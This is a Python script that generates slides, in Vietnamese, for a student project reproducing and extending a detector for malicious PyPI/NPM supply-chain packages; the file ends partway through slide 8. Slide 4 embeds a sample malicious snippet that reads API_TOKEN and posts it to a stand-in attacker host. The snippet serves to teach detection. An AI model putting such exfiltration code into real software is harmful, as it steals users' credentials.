from pptx import Presentation
from pptx.dml.color import RGBColor
from pptx.enum.shapes import MSO_SHAPE
from pptx.enum.text import MSO_ANCHOR, PP_ALIGN
from pptx.util import Inches, Pt


# Color Palette (Modern Cybersecurity Theme)
NAVY_DARK = RGBColor(15, 23, 42)      # #0F172A
SLATE_TEXT = RGBColor(30, 41, 59)     # #1E293B
SLATE_MUTED = RGBColor(100, 116, 139) # #64748B
BG_LIGHT = RGBColor(248, 250, 252)    # #F8FAFC
WHITE = RGBColor(255, 255, 255)
CARD_BORDER = RGBColor(226, 232, 240) # #E2E8F0

ACCENT_BLUE = RGBColor(2, 132, 199)   # #0284C7
ACCENT_CYAN = RGBColor(56, 189, 248)  # #38BDF8
ACCENT_GREEN = RGBColor(5, 150, 105)  # #059669
ACCENT_RED = RGBColor(220, 38, 38)    # #DC2626
ACCENT_AMBER = RGBColor(217, 119, 6)  # #D97706

SOFT_BLUE = RGBColor(224, 242, 254)   # #E0F2FE
SOFT_GREEN = RGBColor(209, 250, 229)  # #D1FAE5
SOFT_RED = RGBColor(254, 226, 226)    # #FEE2E2
SOFT_AMBER = RGBColor(254, 243, 199)  # #FEF3C7

FONT_MAIN = "Segoe UI"
TOTAL_SLIDES = 15


# =============================================================================
# PPTX HELPER FUNCTIONS (100% NATIVE EDITABLE SHAPES)
# =============================================================================
def set_bg(slide, color):
    bg = slide.background
    fill = bg.fill
    fill.solid()
    fill.fore_color.rgb = color


def add_header(slide, title: str, subtitle: str, page_num: int):
    bar = slide.shapes.add_shape(MSO_SHAPE.RECTANGLE, Inches(0), Inches(0), Inches(13.333), Inches(0.08))
    bar.fill.solid()
    bar.fill.fore_color.rgb = ACCENT_BLUE
    bar.line.fill.background()

    tb = slide.shapes.add_textbox(Inches(0.6), Inches(0.28), Inches(11.8), Inches(0.55))
    tf = tb.text_frame
    tf.word_wrap = True
    p = tf.paragraphs[0]
    p.text = title
    p.font.name = FONT_MAIN
    p.font.size = Pt(25)
    p.font.bold = True
    p.font.color.rgb = NAVY_DARK

    stb = slide.shapes.add_textbox(Inches(0.6), Inches(0.82), Inches(11.8), Inches(0.35))
    sp = stb.text_frame.paragraphs[0]
    sp.text = subtitle
    sp.font.name = FONT_MAIN
    sp.font.size = Pt(13)
    sp.font.color.rgb = SLATE_MUTED

    line = slide.shapes.add_shape(MSO_SHAPE.RECTANGLE, Inches(0.6), Inches(1.22), Inches(12.133), Inches(0.02))
    line.fill.solid()
    line.fill.fore_color.rgb = CARD_BORDER
    line.line.fill.background()

    ft = slide.shapes.add_textbox(Inches(0.6), Inches(7.05), Inches(10.0), Inches(0.3))
    fp = ft.text_frame.paragraphs[0]
    fp.text = "Môn An toàn mạng  |  Mini-PYGUARD (USENIX Security '26 Prototype + 5 Extensions)"
    fp.font.name = FONT_MAIN
    fp.font.size = Pt(10)
    fp.font.color.rgb = SLATE_MUTED

    pg = slide.shapes.add_textbox(Inches(11.8), Inches(7.05), Inches(0.95), Inches(0.3))
    pgp = pg.text_frame.paragraphs[0]
    pgp.text = f"{page_num} / {TOTAL_SLIDES}"
    pgp.alignment = PP_ALIGN.RIGHT
    pgp.font.name = FONT_MAIN
    pgp.font.size = Pt(10)
    pgp.font.bold = True
    pgp.font.color.rgb = ACCENT_BLUE


def add_card(slide, left, top, width, height, title, bullets, accent_color=ACCENT_BLUE, bg_color=WHITE, font_size=12.5, space_after=4.5):
    shape = slide.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, left, top, width, height)
    shape.adjustments[0] = 0.04
    shape.fill.solid()
    shape.fill.fore_color.rgb = bg_color
    shape.line.color.rgb = CARD_BORDER
    shape.line.width = Pt(1)

    stripe = slide.shapes.add_shape(MSO_SHAPE.RECTANGLE, left, top + Inches(0.14), Inches(0.08), height - Inches(0.28))
    stripe.fill.solid()
    stripe.fill.fore_color.rgb = accent_color
    stripe.line.fill.background()

    tb = slide.shapes.add_textbox(left + Inches(0.24), top + Inches(0.08), width - Inches(0.36), Inches(0.38))
    tf = tb.text_frame
    tf.word_wrap = True
    p = tf.paragraphs[0]
    p.text = title
    p.font.name = FONT_MAIN
    p.font.size = Pt(14.5)
    p.font.bold = True
    p.font.color.rgb = accent_color

    btb = slide.shapes.add_textbox(left + Inches(0.24), top + Inches(0.46), width - Inches(0.36), height - Inches(0.52))
    btf = btb.text_frame
    btf.word_wrap = True
    for i, item in enumerate(bullets):
        bp = btf.paragraphs[0] if i == 0 else btf.add_paragraph()
        bp.space_after = Pt(space_after)
        if isinstance(item, tuple):
            lead, rest = item
            r1 = bp.add_run()
            r1.text = f"• {lead}: "
            r1.font.name = FONT_MAIN
            r1.font.size = Pt(font_size)
            r1.font.bold = True
            r1.font.color.rgb = NAVY_DARK
            r2 = bp.add_run()
            r2.text = rest
            r2.font.name = FONT_MAIN
            r2.font.size = Pt(font_size)
            r2.font.color.rgb = SLATE_TEXT
        else:
            bp.text = f"• {item}"
            bp.font.name = FONT_MAIN
            bp.font.size = Pt(font_size)
            bp.font.color.rgb = SLATE_TEXT


def add_badge(slide, left, top, width, height, text, bg_color, text_color=WHITE, font_size=12):
    box = slide.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, left, top, width, height)
    box.adjustments[0] = 0.15
    box.fill.solid()
    box.fill.fore_color.rgb = bg_color
    box.line.fill.background()
    tf = box.text_frame
    tf.word_wrap = True
    tf.vertical_anchor = MSO_ANCHOR.MIDDLE
    p = tf.paragraphs[0]
    p.text = text
    p.alignment = PP_ALIGN.CENTER
    p.font.name = FONT_MAIN
    p.font.size = Pt(font_size)
    p.font.bold = True
    p.font.color.rgb = text_color


def add_code_box(slide, left, top, width, height, title, code_text, tag_text, tag_color):
    card = slide.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, left, top, width, height)
    card.adjustments[0] = 0.04
    card.fill.solid()
    card.fill.fore_color.rgb = WHITE
    card.line.color.rgb = tag_color
    card.line.width = Pt(1.5)

    tb = slide.shapes.add_textbox(left + Inches(0.2), top + Inches(0.12), width - Inches(2.0), Inches(0.38))
    p = tb.text_frame.paragraphs[0]
    p.text = title
    p.font.name = FONT_MAIN
    p.font.size = Pt(14)
    p.font.bold = True
    p.font.color.rgb = NAVY_DARK

    add_badge(slide, left + width - Inches(1.65), top + Inches(0.12), Inches(1.45), Inches(0.34),
              tag_text, tag_color, WHITE, 11)

    term = slide.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, left + Inches(0.2), top + Inches(0.58),
                                  width - Inches(0.4), height - Inches(0.76))
    term.adjustments[0] = 0.04
    term.fill.solid()
    term.fill.fore_color.rgb = NAVY_DARK
    term.line.fill.background()

    ctb = slide.shapes.add_textbox(left + Inches(0.34), top + Inches(0.68), width - Inches(0.68), height - Inches(0.96))
    ctb.text_frame.word_wrap = True
    cp = ctb.text_frame.paragraphs[0]
    cp.text = code_text
    cp.font.name = "Consolas"
    cp.font.size = Pt(11.5)
    cp.font.color.rgb = RGBColor(226, 232, 240)


def add_diag_box(slide, left, top, width, height, title, lines, border_col, fill_col=WHITE, title_size=13, body_size=12):
    """Single editable rounded box containing a bold colored title and body lines."""
    box = slide.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, left, top, width, height)
    box.adjustments[0] = 0.08
    box.fill.solid()
    box.fill.fore_color.rgb = fill_col
    box.line.color.rgb = border_col
    box.line.width = Pt(1.8)

    tf = box.text_frame
    tf.word_wrap = True
    tf.vertical_anchor = MSO_ANCHOR.MIDDLE
    tf.margin_left = Inches(0.1)
    tf.margin_right = Inches(0.1)
    tf.margin_top = Inches(0.08)
    tf.margin_bottom = Inches(0.08)

    p0 = tf.paragraphs[0]
    p0.text = title
    p0.alignment = PP_ALIGN.CENTER
    p0.space_after = Pt(5)
    p0.font.name = FONT_MAIN
    p0.font.size = Pt(title_size)
    p0.font.bold = True
    p0.font.color.rgb = border_col

    for line in lines:
        p = tf.add_paragraph()
        p.text = line
        p.alignment = PP_ALIGN.CENTER
        p.space_after = Pt(2.5)
        p.font.name = FONT_MAIN
        p.font.size = Pt(body_size)
        p.font.color.rgb = SLATE_TEXT
    return box


def add_diag_arrow(slide, left, top, width=Inches(0.26), height=Inches(0.28), color=SLATE_MUTED):
    arr = slide.shapes.add_shape(MSO_SHAPE.RIGHT_ARROW, left, top, width, height)
    arr.fill.solid()
    arr.fill.fore_color.rgb = color
    arr.line.fill.background()
    return arr


def add_diag_panel(slide, left, top, width, height, border_col):
    panel = slide.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, left, top, width, height)
    panel.adjustments[0] = 0.05
    panel.fill.solid()
    panel.fill.fore_color.rgb = WHITE
    panel.line.color.rgb = border_col
    panel.line.width = Pt(1.5)
    return panel


def build_presentation():
    prs = Presentation()
    prs.slide_width = Inches(13.333)
    prs.slide_height = Inches(7.5)
    blank = prs.slide_layouts[6]

    # =========================================================================
    # SLIDE 1: COVER
    # =========================================================================
    s1 = prs.slides.add_slide(blank)
    set_bg(s1, NAVY_DARK)

    strip = s1.shapes.add_shape(MSO_SHAPE.RECTANGLE, Inches(0), Inches(0), Inches(0.22), Inches(7.5))
    strip.fill.solid()
    strip.fill.fore_color.rgb = ACCENT_CYAN
    strip.line.fill.background()

    add_badge(s1, Inches(0.85), Inches(0.75), Inches(3.8), Inches(0.45),
              "ĐỒ ÁN MÔN HỌC: AN TOÀN MẠNG", ACCENT_BLUE, WHITE, 12)

    t1 = s1.shapes.add_textbox(Inches(0.85), Inches(1.55), Inches(11.6), Inches(1.1))
    p = t1.text_frame.paragraphs[0]
    p.text = "MINI-PYGUARD"
    p.font.name = FONT_MAIN
    p.font.size = Pt(54)
    p.font.bold = True
    p.font.color.rgb = WHITE

    sub1 = s1.shapes.add_textbox(Inches(0.85), Inches(2.65), Inches(11.4), Inches(1.1))
    sub1.text_frame.word_wrap = True
    sp = sub1.text_frame.paragraphs[0]
    sp.text = "Phát hiện gói mã độc chuỗi cung ứng hướng tri thức (PyPI & NPM)"
    sp.font.name = FONT_MAIN
    sp.font.size = Pt(22)
    sp.font.color.rgb = ACCENT_CYAN

    sp2 = sub1.text_frame.add_paragraph()
    sp2.space_before = Pt(8)
    sp2.text = "Tái lập bài báo PYGUARD (USENIX Security '26) và mở rộng 5 lớp phòng thủ khắc phục hạn chế bài báo"
    sp2.font.name = FONT_MAIN
    sp2.font.size = Pt(14.5)
    sp2.font.color.rgb = RGBColor(203, 213, 225)

    panel = s1.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, Inches(0.85), Inches(4.45), Inches(11.6), Inches(2.2))
    panel.adjustments[0] = 0.05
    panel.fill.solid()
    panel.fill.fore_color.rgb = RGBColor(30, 41, 59)
    panel.line.color.rgb = RGBColor(51, 65, 85)

    info_tb = s1.shapes.add_textbox(Inches(1.2), Inches(4.7), Inches(10.8), Inches(1.8))
    itf = info_tb.text_frame
    itf.word_wrap = True
    rows = [
        ("Giảng viên hướng dẫn: ", "ThS. Nghi Hoàng Khoa"),
        ("Nhóm thực hiện: ", "24521661 – Lương Hoàng Thiện   |   24520484 – Nguyễn Tuấn Hiệp"),
        ("Mã nguồn dự án: ", "https://github.com/lht8787/mini-pyguard"),
    ]
    for idx, (k, v) in enumerate(rows):
        ip = itf.paragraphs[0] if idx == 0 else itf.add_paragraph()
        ip.space_after = Pt(10)
        r1 = ip.add_run()
        r1.text = k
        r1.font.name = FONT_MAIN
        r1.font.size = Pt(15)
        r1.font.bold = True
        r1.font.color.rgb = ACCENT_CYAN
        r2 = ip.add_run()
        r2.text = v
        r2.font.name = FONT_MAIN
        r2.font.size = Pt(15)
        r2.font.color.rgb = WHITE

    # =========================================================================
    # SLIDE 2: CONTEXT & CURRENT ANALYSIS TOOLS LANDSCAPE
    # =========================================================================
    s2 = prs.slides.add_slide(blank)
    set_bg(s2, BG_LIGHT)
    add_header(s2, "Bối cảnh chuỗi cung ứng & Các công cụ phân tích hiện nay",
               "Nguy cơ từ kho gói mở (PyPI/NPM) và khoảng trống của 4 nhóm công cụ phát hiện mã độc hiện tại", 2)

    add_card(s2, Inches(0.6), Inches(1.38), Inches(12.13), Inches(1.42),
             "Bối cảnh tấn công chuỗi cung ứng phần mềm (OSS Supply-Chain Attacks)",
             [
                 ("Quy mô & Tốc độ lây lan", "PyPI/NPM lưu hàng triệu gói mở; chỉ 1 gói typosquatting hay dependency confusion có thể lây hàng nghìn máy sau vài giờ."),
                 ("Cơ chế kích hoạt ngầm", "Mã độc ẩn trong setup.py (PyPI) hoặc postinstall (NPM) để đánh cắp API_TOKEN, SSH key, .npmrc ngay khi cài đặt."),
             ], ACCENT_RED, WHITE, 12.5, 4.0)

    t_tools = s2.shapes.add_table(5, 4, Inches(0.6), Inches(2.96), Inches(12.13), Inches(3.92)).table
    tw = [Inches(2.5), Inches(2.5), Inches(2.85), Inches(4.28)]
    for i, w_ in enumerate(tw):
        t_tools.columns[i].width = w_

    t_headers = ["Nhóm công cụ hiện nay", "Đại diện tiêu biểu", "Ưu điểm chính", "Hạn chế cốt lõi cần giải quyết"]
    t_rows = [
        ("1. Phân tích tĩnh\n(Rule / Heuristic)", "GuardDog, Bandit4Mal,\nOSSGadget, YARA", "Tốc độ nhanh, dễ tích hợp CI/CD, không cần chạy mã.", "Báo động giả (FP) rất cao khi mã sạch dùng API nhạy cảm; dễ bị né bằng đổi alias."),
        ("2. Phân tích động\n(Sandbox / Runtime)", "Cuckoo, OSS Package\nAnalysis (Google)", "Quan sát trực tiếp hành vi mạng & hệ thống thực tế.", "Tốn tài nguyên, chậm; dễ bị né bằng anti-VM, trì hoãn thời gian hoặc thiếu điều kiện chạy."),
        ("3. Học máy / Học sâu\n(ML / DL truyền thống)", "CodeBERT, GNN,\nRandom Forest", "Tự động học đặc trưng từ tập dữ liệu lớn.", "Mô hình hộp đen (khó giải thích), cần nhiều nhãn, kém hiệu quả với mã độc zero-day."),
        ("4. LLM đơn thuần\n(Zero-shot Prompting)", "GPT-4 / Gemini\nquét trực tiếp code", "Hiểu ngữ nghĩa mã nguồn và giải thích tự nhiên.", "Thiếu kho tri thức chuẩn hóa, chi phí cao, dễ ảo giác (hallucination) và Prompt Injection."),
    ]

    for c, h in enumerate(t_headers):
        cell = t_tools.cell(0, c)
        cell.fill.solid()
        cell.fill.fore_color.rgb = NAVY_DARK
        cell.vertical_anchor = MSO_ANCHOR.MIDDLE
        p = cell.text_frame.paragraphs[0]
        p.text = h
        p.font.name = FONT_MAIN
        p.font.size = Pt(13)
        p.font.bold = True
        p.font.color.rgb = WHITE

    for r_idx, row in enumerate(t_rows, start=1):
        bg = WHITE if r_idx % 2 == 1 else RGBColor(241, 245, 249)
        for c_idx, val in enumerate(row):
            cell = t_tools.cell(r_idx, c_idx)
            cell.fill.solid()
            cell.fill.fore_color.rgb = bg
            cell.vertical_anchor = MSO_ANCHOR.MIDDLE
            p = cell.text_frame.paragraphs[0]
            p.text = val
            p.font.name = FONT_MAIN
            p.font.size = Pt(12.2)
            if c_idx == 0:
                p.font.bold = True
                p.font.color.rgb = ACCENT_BLUE
            elif c_idx == 3:
                p.font.color.rgb = ACCENT_RED
            else:
                p.font.color.rgb = SLATE_TEXT

    # =========================================================================
    # SLIDE 3: PYGUARD PAPER OVERVIEW & ALL 4 CONTRIBUTIONS
    # =========================================================================
    s3 = prs.slides.add_slide(blank)
    set_bg(s3, BG_LIGHT)
    add_header(s3, "Tổng quan bài báo PYGUARD & 4 Đóng góp cốt lõi",
               "Bài báo USENIX Security 2026: Phát hiện gói mã độc hướng tri thức (Knowledge-Driven Detection)", 3)

    add_card(s3, Inches(0.6), Inches(1.38), Inches(12.13), Inches(1.28),
             "Bài toán đầu vào – đầu ra của PYGUARD",
             [
                 ("Đầu vào (Input)", "Gói phần mềm chưa cài đặt gồm mã nguồn (.py / .js), metadata (setup.py, package.json) và tài liệu mô tả (README.md)."),
                 ("Đầu ra (Output)", "Phán quyết BENIGN hoặc MALICIOUS kèm chuỗi hành vi chuẩn hóa, mẫu kích hoạt và lý do giải thích minh bạch."),
             ], NAVY_DARK, WHITE, 12.5, 3.5)

    add_card(s3, Inches(0.6), Inches(2.82), Inches(5.9), Inches(1.96),
             "Contribution 1: Kho tri thức & Khai phá mẫu",
             [
                 ("Hệ thống Taxonomy", "Bộ chuẩn hóa 3 chiều (Action, Object, Intention) bao quát hành vi mã độc chuỗi cung ứng."),
                 ("Khai phá PrefixSpan", "Phân tách mẫu Tất định (Deterministic) và Cần biện minh (Justifiable), rút gọn bằng Greedy Set Cover."),
             ], ACCENT_BLUE, WHITE, 12.3, 4.0)

    add_card(s3, Inches(6.83), Inches(2.82), Inches(5.9), Inches(1.96),
             "Contribution 2: Trừu tượng hóa hành vi bằng LLM",
             [
                 ("Chuẩn hóa chuỗi", "Chuyển mã nguồn phức tạp, dùng bí danh (alias) hoặc che giấu về chuỗi bộ ba thống nhất."),
                 ("Độc lập cú pháp", "Các biến thể viết bằng requests, urllib hay http.client đều quy về cùng một mẫu hành vi."),
             ], ACCENT_BLUE, WHITE, 12.3, 4.0)

    add_card(s3, Inches(0.6), Inches(4.94), Inches(5.9), Inches(1.96),
             "Contribution 3: Suy luận hướng tri thức (FAISS + RAG)",
             [
                 ("Truy xuất 2 tầng", "Dual FAISS tìm Top-K ca Sạch & Mã độc gần nhất theo chuỗi (sim_s) và ngữ cảnh code (sim_c)."),
                 ("Loại bỏ báo động giả", "Chỉ gọi LLM RAG cho vùng xám (Justifiable), đối chiếu dữ liệu, đích mạng và README.md."),
             ], ACCENT_GREEN, WHITE, 12.3, 4.0)

    add_card(s3, Inches(6.83), Inches(4.94), Inches(5.9), Inches(1.96),
             "Contribution 4: Đánh giá thực nghiệm & Đa hệ sinh thái",
             [
                 ("Hiệu năng trên PyPI", "Đạt độ chính xác rất cao, giảm mạnh FP so với GuardDog/Bandit4Mal, bắt nhiều zero-day."),
                 ("Mở rộng chéo (RQ5)", "Chứng minh kho tri thức chuỗi hành vi PyPI có thể tái sử dụng sang hệ sinh thái NPM."),
             ], ACCENT_AMBER, WHITE, 12.3, 4.0)

    # =========================================================================
    # SLIDE 4: MOTIVATING EXAMPLE (FIGURE 1 OF PAPER)
    # =========================================================================
    s4 = prs.slides.add_slide(blank)
    set_bg(s4, BG_LIGHT)
    add_header(s4, "Động lực nghiên cứu: Ví dụ Figure 1 trong bài báo",
               "Tại sao hai gói có chuỗi API giống hệt nhau nhưng một gói là SẠCH và một gói là MÃ ĐỘC?", 4)

    code_benign = (
        "# Gói sạch: gen_wrappers (đọc cấu hình cục bộ)\n"
        "import os, urllib.parse, urllib.request\n\n"
        "region = os.getenv('APP_REGION', 'us-east')\n"
        "params = urllib.parse.urlencode({'region': region})\n"
        "req = urllib.request.Request(\n"
        "    'http://127.0.0.1:8080/health', data=params.encode()\n"
        ")\n"
        "urllib.request.urlopen(req)"
    )
    code_mal = (
        "# Gói độc hại: gmgeoip (đánh cắp API_TOKEN)\n"
        "import os, urllib.parse, urllib.request\n\n"
        "token = os.getenv('API_TOKEN')\n"
        "payload = urllib.parse.urlencode({'k': token})\n"
        "req = urllib.request.Request(\n"
        "    'https://attacker.invalid/collect', data=payload.encode()\n"
        ")\n"
        "urllib.request.urlopen(req)"
    )

    add_code_box(s4, Inches(0.6), Inches(1.48), Inches(5.9), Inches(3.25),
                 "Figure 1(a): gen_wrappers (Gói hợp lệ)", code_benign, "BENIGN", ACCENT_GREEN)
    add_code_box(s4, Inches(6.83), Inches(1.48), Inches(5.9), Inches(3.25),
                 "Figure 1(b): gmgeoip (Gói mã độc)", code_mal, "MALICIOUS", ACCENT_RED)

    add_card(s4, Inches(0.6), Inches(4.95), Inches(12.13), Inches(1.92),
             "Bài học rút ra từ Figure 1 (Bản chất của Justifiable Pattern)",
             [
                 ("Chuỗi hành vi giống nhau 100%", "get_env_var  →  encode_url_parameters  →  build_http_request  →  open_url_connection."),
                 ("Khác biệt nằm ở ngữ cảnh (Object & Destination)", "gen_wrappers đọc biến thường (APP_REGION) gửi tới localhost; gmgeoip đọc bí mật (API_TOKEN) tuồn ra tên miền ngoài."),
                 ("Kết luận", "Công cụ tĩnh truyền thống sẽ báo động giả (FP) trên gen_wrappers. PYGUARD dùng FAISS + RAG để phân biệt chính xác cả hai."),
             ], ACCENT_AMBER, WHITE, 12.3, 4.0)

    # =========================================================================
    # SLIDE 5: PROJECT OBJECTIVES & SCOPE (NATIVE EDITABLE BLOCKS)
    # =========================================================================
    s5 = prs.slides.add_slide(blank)
    set_bg(s5, BG_LIGHT)
    add_header(s5, "Mục tiêu & Phạm vi thực hiện của Mini-PYGUARD",
               "Từ nghiên cứu bài báo gốc đến xây dựng hệ thống chạy thực tế và vá 5 giới hạn của tác giả", 5)

    add_card(s5, Inches(0.6), Inches(1.38), Inches(5.9), Inches(3.34),
             "Phần 1: Tái lập trọn vẹn lõi PYGUARD",
             [
                 ("AST Alias Extractor", "Phân tích AST, tự động phân giải bí danh (import os as x)."),
                 ("Chuẩn hóa 3 Taxonomy", "Action, Object, Intention + Hybrid Rule & Gemini Auto-Retry."),
                 ("PrefixSpan (Algorithm 1)", "Đủ 3 pha (Deterministic, Justifiable, Set Cover) đạt phủ 100%."),
                 ("Dual FAISS & Package", "Vector 3072-d (gemini-embedding-001) + quét PyPI & NPM."),
             ], ACCENT_BLUE, WHITE, 12.5, 3.5)

    add_card(s5, Inches(6.83), Inches(1.38), Inches(5.9), Inches(3.34),
             "Phần 2: Mở rộng 5 lớp phòng thủ vượt bài báo gốc",
             [
                 ("Ext #1 Supply-Chain", "Bắt Dependency Confusion, Remote Repo & Binary/Script."),
                 ("Ext #2 Prompt Sanitizer", "Gọt comment/docstring bằng AST + lọc README + Hardening."),
                 ("Ext #3 Cross-File Graph", "Nối chuỗi hành vi xuyên file đánh bại Split-Payload."),
                 ("Ext #4 & #5 Adapter/Học", "NPM Adapter, AST Grounding chặn ảo giác & tự học --learn."),
             ], ACCENT_GREEN, WHITE, 12.5, 3.5)

    # Editable diagram blocks (Slide 5)
    add_diag_box(s5, Inches(0.6), Inches(4.92), Inches(3.7), Inches(1.95),
                 "LÕI PYGUARD (USENIX '26)",
                 ["AST Alias + 3 Taxonomy (A, O, I)", "PrefixSpan + Dual FAISS 3072-d", "Quét Package PyPI & NPM"],
                 ACCENT_BLUE, SOFT_BLUE, 13.5, 12)
    plus_tb = s5.shapes.add_textbox(Inches(4.35), Inches(5.55), Inches(0.45), Inches(0.65))
    pp = plus_tb.text_frame.paragraphs[0]
    pp.text = "+"
    pp.alignment = PP_ALIGN.CENTER
    pp.font.name = FONT_MAIN
    pp.font.size = Pt(30)
    pp.font.bold = True
    pp.font.color.rgb = NAVY_DARK

    add_diag_box(s5, Inches(4.85), Inches(4.92), Inches(3.85), Inches(1.95),
                 "5 LỚP PHÒNG THỦ MỞ RỘNG",
                 ["Ext #1 Supply-Chain | #2 Sanitizer", "Ext #3 Cross-File | #4 NPM Adapter", "Ext #5 Grounding & --learn"],
                 ACCENT_AMBER, SOFT_AMBER, 13.5, 12)
    add_diag_arrow(s5, Inches(8.8), Inches(5.76), Inches(0.32), Inches(0.3), NAVY_DARK)
    add_diag_box(s5, Inches(9.21), Inches(4.92), Inches(3.52), Inches(1.95),
                 "KẾT QUẢ MINI-PYGUARD",
                 ["13/13 Mẫu (100% Acc)", "7/7 Gói (0 FP / 0 FN)", "FAISS tự học: 18 ca"],
                 ACCENT_GREEN, SOFT_GREEN, 13.5, 12.5)

    # =========================================================================
    # SLIDE 6: OVERALL ARCHITECTURE
    # =========================================================================
    s6 = prs.slides.add_slide(blank)
    set_bg(s6, BG_LIGHT)
    add_header(s6, "Kiến trúc tổng thể Mini-PYGUARD",
               "Pipeline 5 tầng kết hợp phân tích tĩnh AST, khai phá mẫu, FAISS Vector Store và LLM RAG", 6)

    stages = [
        ("STAGE 0", "Audit & Sanitizer\n(Ext #1, #2, #4)", "Quét Dependency Confusion,\nBinary/Script, NPM hooks\n& gọt Prompt Injection", ACCENT_AMBER),
        ("STAGE 1", "AST / JS\nExtractor", "Phân giải bí danh (alias),\nbóc tách API nhạy cảm\ntheo đúng thứ tự thực thi", ACCENT_BLUE),
        ("STAGE 2", "LLM Mapper &\nAST Grounding", "Ánh xạ bộ ba (A, O, I)\nqua 3 Taxonomy + chặn\nảo giác (Ext #5A)", ACCENT_BLUE),
        ("STAGE 3", "PrefixSpan &\nCross-File", "Đối khớp mẫu P_opt &\nnối chuỗi hành vi xuyên\nnhiều file (Ext #3)", ACCENT_BLUE),
        ("STAGE 4", "Dual FAISS &\nRAG Verifier", "Truy xuất Top-K (3072d)\n+ suy luận ngữ cảnh &\ntự học --learn (Ext #5B)", ACCENT_GREEN),
    ]

    x = Inches(0.55)
    w = Inches(2.28)
    for idx, (tag, name, desc, col) in enumerate(stages):
        box = s6.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, x, Inches(1.85), w, Inches(3.25))
        box.adjustments[0] = 0.06
        box.fill.solid()
        box.fill.fore_color.rgb = WHITE
        box.line.color.rgb = col
        box.line.width = Pt(1.8)

        add_badge(s6, x + Inches(0.25), Inches(2.02), w - Inches(0.5), Inches(0.36), tag, col, WHITE, 11)

        ntb = s6.shapes.add_textbox(x + Inches(0.12), Inches(2.52), w - Inches(0.24), Inches(0.75))
        ntb.text_frame.word_wrap = True
        np_ = ntb.text_frame.paragraphs[0]
        np_.text = name
        np_.alignment = PP_ALIGN.CENTER
        np_.font.name = FONT_MAIN
        np_.font.size = Pt(14)
        np_.font.bold = True
        np_.font.color.rgb = NAVY_DARK

        dtb = s6.shapes.add_textbox(x + Inches(0.12), Inches(3.38), w - Inches(0.24), Inches(1.5))
        dtb.text_frame.word_wrap = True
        dp = dtb.text_frame.paragraphs[0]
        dp.text = desc
        dp.alignment = PP_ALIGN.CENTER
        dp.font.name = FONT_MAIN
        dp.font.size = Pt(11.8)
        dp.font.color.rgb = SLATE_TEXT

        if idx < len(stages) - 1:
            add_diag_arrow(s6, x + w + Inches(0.04), Inches(3.32), Inches(0.2), Inches(0.28), SLATE_MUTED)

        x += w + Inches(0.28)

    add_card(s6, Inches(0.55), Inches(5.42), Inches(12.23), Inches(1.36),
             "Cơ chế vận hành thực tế",
             [
                 ("Mô hình ngôn ngữ & Embedding", "Google GenAI SDK (gemini-3.5-flash-lite + gemini-embedding-001 3072 chiều), tự động retry với Exponential Backoff khi gặp lỗi 429/503."),
                 ("Đầu ra minh bạch", "Xuất báo cáo JSON chi tiết vào output/ gồm chuỗi hành vi, cảnh báo Supply-Chain/Injection, đồ thị xuyên file và lý do giải thích."),
             ], NAVY_DARK, WHITE, 12.2, 3.5)

    # =========================================================================
    # SLIDE 7: BEHAVIORAL ABSTRACTION & PREFIXSPAN (NATIVE EDITABLE BLOCKS)
    # =========================================================================
    s7 = prs.slides.add_slide(blank)
    set_bg(s7, BG_LIGHT)
    add_header(s7, "Trừu tượng hóa hành vi & Khai phá mẫu (Contrib 1 & 2)",
               "Chuẩn hóa mã nguồn về chuỗi hành vi và khai phá tập mẫu tối ưu bằng thuật toán PrefixSpan", 7)

    add_card(s7, Inches(0.6), Inches(1.38), Inches(5.9), Inches(3.34),
             "Bộ ba hành vi (Action, Object, Intention)",
             [
                 ("Action Taxonomy", "Chuẩn hóa API đa dạng (os.getenv, process.env → get_env_var)."),
                 ("Object Taxonomy", "Phân biệt cấu hình thường (APP_REGION) với bí mật (API_TOKEN)."),
                 ("Intention Taxonomy", "Gán mục đích (config_retrieval vs. credential_harvesting)."),
                 ("Chống che giấu", "AST phân giải alias (import os as x → os.getenv) trước ánh xạ."),
             ], ACCENT_BLUE, WHITE, 12.5, 3.5)

    add_card(s7, Inches(6.83), Inches(1.38), Inches(5.9), Inches(3.34),
             "Khai phá phân cấp PrefixSpan (Algorithm 1)",
             [
                 ("Pha 1 – Deterministic", "Chuỗi xuất hiện độc quyền ở tập Mã độc hoặc tập Sạch."),
                 ("Pha 2 – Justifiable", "Chuỗi vùng xám có ở cả hai tập cần suy luận ngữ cảnh."),
                 ("Pha 3 – Set Cover", "Rút gọn thành tập tối ưu P_opt đảm bảo độ phủ tối đa."),
                 ("Kết quả thực nghiệm", "Đạt độ phủ 100.0% (45 mẫu thô → 6 mẫu P_opt)."),
             ], ACCENT_GREEN, WHITE, 12.5, 3.5)

    # Editable diagram blocks (Slide 7)
    s7_boxes = [
        ("1. CODE CÓ ALIAS", ["import os as x", "x.getenv('API_TOKEN')", "requests.post(url)"], NAVY_DARK, WHITE),
        ("2. BỘ BA (A, O, I)", ["A: get_env_var", "O: sensitive_cred", "I: cred_harvesting"], ACCENT_BLUE, SOFT_BLUE),
        ("3. PREFIXSPAN", ["Pha 1: Deterministic", "Pha 2: Justifiable", "Pha 3: Greedy Cover"], ACCENT_AMBER, SOFT_AMBER),
        ("4. TẬP MẪU P_opt", ["45 thô → 6 P_opt", "Độ phủ: 100.0%", "mined_patterns.json"], ACCENT_GREEN, SOFT_GREEN),
    ]
    bx = Inches(0.6)
    bw = Inches(2.75)
    for idx, (t, ls, bcol, fcol) in enumerate(s7_boxes):
        add_diag_box(s7, bx, Inches(4.92), bw, Inches(1.95), t, ls, bcol, fcol, 13, 12)
        if idx < len(s7_boxes) - 1:
            add_diag_arrow(s7, bx + bw + Inches(0.06), Inches(5.76), Inches(0.25), Inches(0.28), ACCENT_BLUE)
        bx += bw + Inches(0.37)

    # =========================================================================
    # SLIDE 8: DUAL FAISS & RAG VERIFIER (NATIVE EDITABLE BLOCKS)
    # =========================================================================
    s8 = prs.slides.add_slide(blank)
    set_bg(s8, BG_LIGHT)
    add_header(s8, "Truy xuất FAISS & Suy luận RAG (Contrib 3)",
